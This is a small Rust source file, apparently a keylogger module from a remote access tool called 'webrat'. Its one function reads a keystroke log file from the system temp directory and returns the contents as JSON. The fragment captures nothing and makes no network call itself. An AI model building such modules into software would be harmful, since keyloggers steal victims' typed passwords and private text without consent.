// src/modules/keylogger.rs
use serde_json::{json, Value};

pub fn read() -> Value {
    let path = std::env::temp_dir().join("webrat_kl.log");
    match std::fs::read_to_string(&path) {
        Ok(data) => json!({"log": data}),
        Err(_) => json!({"log": ""}),
    }
}
